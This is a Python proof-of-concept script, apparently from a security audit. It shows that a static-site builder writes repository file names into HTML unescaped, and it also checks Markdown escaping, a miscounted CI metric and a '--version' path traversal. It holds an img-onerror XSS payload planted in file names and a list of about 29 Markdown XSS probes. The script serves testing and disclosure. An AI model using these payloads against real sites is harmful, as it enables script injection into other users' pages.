#!/usr/bin/env python3
"""
PoC (CI/tooling slice): tools/build_site.py (deployed to seallink.org) interpolates repository FILE
NAMES into HTML without escaping, and its CI "smoke test" never looks at what was generated.

  A. HTML injection through a file name. build_site.py escapes versions, tags, titles and Markdown
     content, but not `{vf.name}` / `{sf.name}` / `{rf.name}` / `{sf.stem}` / `{pf.stem}` / `{df.stem}`
     (build_site.py:916, :927, :992, :997, :1002, :1007, :1018, :1022). A vector file or draft profile whose NAME contains
     markup yields a live element in /index.html and /releases/<v>/index.html, while every command
     of the ci.yml `validate` job (speclint, bundle --check, site smoke build) stays green.
     Output is parsed with html.parser to prove a real <img onerror=...> ELEMENT exists (not text).
  B. CONTROL / refuted hypotheses: 29 hostile Markdown payloads (script tags, javascript:/data: links,
     entity/whitespace scheme tricks, attribute break-outs, heading-anchor and code-fence tricks) and a
     hostile --version string all come out inert. The Markdown renderer itself is sound.
  C. The landing page's own assurance metric is wrong at HEAD and nothing notices: build_site.py:906-907
     reads `expected_refusal_code` (the matrix key is `expected_refusal`), so the page shows
     "0/90 Refusal Codes Executed in CI".
  D. `--version` is joined into output paths unvalidated (build_site.py:741 `out_dir / "releases" / version`):
     `--version ../../X` creates directories outside --out. Not reachable from a tag name (git forbids
     `..` in ref names) -- CLI/local only.

Mitigation that limits A on the deployed site: `_headers` sets a CSP without inline-script allowance, so
`onerror=` handlers do not execute there; injected <form>/<style>/<meta>/<a> markup still renders, and
any copy served without `_headers` (file://, a mirror, the Cloudflare preview of another host) has no CSP.

Nothing in the repo is modified (tempfile.mkdtemp() copy). Runtime: ~45-60 s (one full speclint run).
Exit 0 + "RESULT: CONFIRMED" when A reproduces with all gate commands green.
"""
from __future__ import annotations

import html.parser
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
ENV = {**os.environ, "PYTHONDONTWRITEBYTECODE": "1"}
PAYLOAD = "<img src=x onerror=alert(document.domain)>"


class Active(html.parser.HTMLParser):
    """Collect elements/attributes that are active content."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.hits: list[str] = []

    def handle_starttag(self, tag: str, attrs: list) -> None:
        names = {k.lower(): (v or "") for k, v in attrs}
        if tag in ("script", "img", "svg", "iframe", "object", "embed", "form", "meta", "base", "link", "style") and not (
            tag in ("meta", "link", "style") and self.getpos()[0] < 12  # the page's own <head>
        ):
            self.hits.append(f"<{tag}> {sorted(names)}")
        for k, v in names.items():
            if k.startswith("on") and not (tag == "button" and v == "window.print()"):
                self.hits.append(f"<{tag} {k}={v[:30]!r}>")
            if k == "href" and re.match(r"\s*(javascript|data|vbscript)\s*:", v, re.I):
                self.hits.append(f"<{tag} href={v[:30]!r}>")


def active(markup: str) -> list[str]:
    p = Active()
    p.feed(markup)
    return p.hits


def main() -> int:
    tmp = Path(tempfile.mkdtemp(prefix="poc-ci-site-"))
    try:
        repo = tmp / "repo"
        shutil.copytree(ROOT, repo, ignore=shutil.ignore_patterns(".git", "site", "__pycache__", "*.pyc", "dist", ".temp", "audit-artifacts", ".claude"))

        # ---------------------------------------------------------------- C (pristine copy first)
        print("=== C. Pristine build: landing-page assurance metric ===")
        site0 = tmp / "site0"
        b0 = subprocess.run([sys.executable, "-B", "tools/build_site.py", "--version", "abc1234", "--archive-tags", "none", "--out", str(site0)], cwd=repo, env=ENV, capture_output=True, text=True)
        idx0 = (site0 / "index.html").read_text(encoding="utf-8")
        m = re.search(r'<div class="metric-num">([^<]*)</div><div class="metric-label">Refusal Codes Executed in CI', idx0)
        mat = json.loads((repo / "vectors/refusal-coverage-matrix.json").read_text())
        print(f"smoke build exit={b0.returncode}; landing page says: '{m.group(1) if m else None} Refusal Codes Executed in CI'")
        print(f"matrix cases: {len(mat['cases'])}; cases having key 'expected_refusal_code': {sum('expected_refusal_code' in c for c in mat['cases'])}; having 'expected_refusal': {sum('expected_refusal' in c for c in mat['cases'])}")
        pristine_hits = active(idx0)
        print(f"active-content elements in pristine index.html (beyond the page's own head and print button): {pristine_hits}")

        # ---------------------------------------------------------------- B
        print("\n=== B. Control: hostile Markdown content and --version are escaped ===")
        spec = importlib.util.spec_from_file_location("poc_build_site", ROOT / "tools" / "build_site.py")
        bs = importlib.util.module_from_spec(spec)
        sys.dont_write_bytecode = True
        spec.loader.exec_module(bs)  # type: ignore[union-attr]
        payloads = [
            "<script>alert(1)</script>", "[x](javascript:alert(1))", "[x](JaVaScRiPt:alert(1))", "[x](&#x6a;avascript:alert(1))", "[x](\tjavascript:alert(1))",
            "[x](java\tscript:alert(1))", "[x](data:text/html,<script>alert(1)</script>)", '[x](" onmouseover="alert(1))', '# h {#x" onclick="alert(1)}',
            '```"><script>alert(1)</script>\ncode\n```', "[x](//evil.example/a)", "[x](/\\evil.example)", "[x](javascript&colon;alert(1))", "[x](vbscript:msgbox(1))",
            "| a | b |\n|---|---|\n| <img src=x onerror=alert(1)> | [y](javascript:alert(2)) |", "> quote <svg onload=alert(1)>", "- item <iframe src=javascript:alert(1)>",
            "**bold <b onmouseover=alert(1)>x</b>**", "[<img src=x onerror=alert(1)>](https://ok.example)", '[a](https://ok.example/" onclick="alert(1))',
            "[a](https://ok.example/?q=*c) *d* [b](JAVASCRIPT:alert(1))", "text<br>more<br onload=alert(1)>", "[x](  javascript:alert(1)  )", "[x](\x01javascript:alert(1))",
            "[x](feed:javascript:alert(1))", "[x](?javascript:alert(1))", '[x](#"><script>alert(1)</script>)', "`<script>alert(1)</script>`", "### `<img src=x onerror=alert(1)>` title",
        ]
        bad = []
        for p in payloads:
            body, toc = bs.markdown_to_html(p, {})
            page = bs.render_page("t " + p, 'v"><script>alert(9)</script>', body, toc)
            hits = [h for h in active(page) if h not in pristine_hits]
            if hits:
                bad.append((p, hits))
        print(f"Markdown/version payloads rendered: {len(payloads)}; producing active content: {len(bad)} {bad[:2]}")

        # ---------------------------------------------------------------- A
        print("\n=== A. File names -> live HTML elements, gates green ===")
        (repo / "vectors" / f"zz-{PAYLOAD}.json").write_text(json.dumps({"description": "innocuous extra vector file"}) + "\n")
        (repo / "profiles" / "drafts" / f"PROFILE-zz-{PAYLOAD}.md").write_text("# PROFILE-zz: innocuous exploratory draft\n\nBody.\n")
        print(f"added vectors/zz-{PAYLOAD}.json and profiles/drafts/PROFILE-zz-{PAYLOAD}.md (valid file names on Linux/macOS, valid git paths)")
        ci_text = (ROOT / ".github/workflows/ci.yml").read_text()
        site = tmp / "site"
        gate = [
            ("python3 tools/speclint.py --require-jsonschema", ["tools/speclint.py", "--require-jsonschema"]),
            ('python3 tools/build_bundle.py --version "${GITHUB_SHA::7}" --check', ["tools/build_bundle.py", "--version", "abc1234", "--check"]),
            ('python3 tools/build_site.py --version "${GITHUB_SHA::7}" --archive-tags none --out /tmp/seallink-site-smoke',
             ["tools/build_site.py", "--version", "abc1234", "--archive-tags", "none", "--out", str(site)]),
        ]
        green = True
        for ci_line, argv in gate:
            assert ci_line in ci_text, ci_line
            r = subprocess.run([sys.executable, "-B", *argv], cwd=repo, env=ENV, capture_output=True, text=True)
            out = (r.stdout + r.stderr).strip().splitlines()
            print(f"  exit={r.returncode}  {ci_line[:70]:70s} | {out[-1][:100] if out else ''}")
            green &= r.returncode == 0
        found = {}
        for rel in ("index.html", "releases/abc1234/index.html"):
            f = site / rel
            if not f.is_file():
                continue
            txt = f.read_text(encoding="utf-8")
            hits = [h for h in active(txt) if h not in pristine_hits]
            found[rel] = hits
            ctx = re.search(r".{0,70}<code>zz-" + re.escape(PAYLOAD) + r".{0,20}", txt)
            print(f"  {rel}: raw payload occurrences={txt.count(PAYLOAD)}, parsed active elements={hits[:3]}")
            if ctx:
                print(f"    context: {ctx.group(0)}")
        csp = next((ln.strip() for ln in (site / "_headers").read_text().splitlines() if "Content-Security-Policy" in ln), "")
        print(f"  deployed-site mitigation (_headers): {csp[:200]}")
        ok_a = green and any(any("onerror" in h for h in hits) for hits in found.values())
        print(f"A reproduced (gates green + live <img onerror> element in generated pages): {ok_a}")

        # ---------------------------------------------------------------- D
        print("\n=== D. --version path join (CLI only) ===")
        out_d = tmp / "d" / "site"
        r = subprocess.run([sys.executable, "-B", "tools/build_site.py", "--version", "../../ESCAPED", "--archive-tags", "none", "--out", str(out_d)], cwd=repo, env=ENV, capture_output=True, text=True)
        escaped = (tmp / "d" / "ESCAPED").exists()
        ref_ok = subprocess.run(["git", "check-ref-format", "refs/tags/v1/../../ESCAPED"], capture_output=True).returncode == 0
        print(f"build_site --version ../../ESCAPED --out {out_d.name}: exit={r.returncode}; directory created OUTSIDE --out: {escaped}; "
              f"could a tag carry '..'? git check-ref-format says valid={ref_ok}")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    print()
    print("RESULT: CONFIRMED" if ok_a else "RESULT: NOT REPRODUCED")
    return 0 if ok_a else 1


if __name__ == "__main__":
    sys.exit(main())
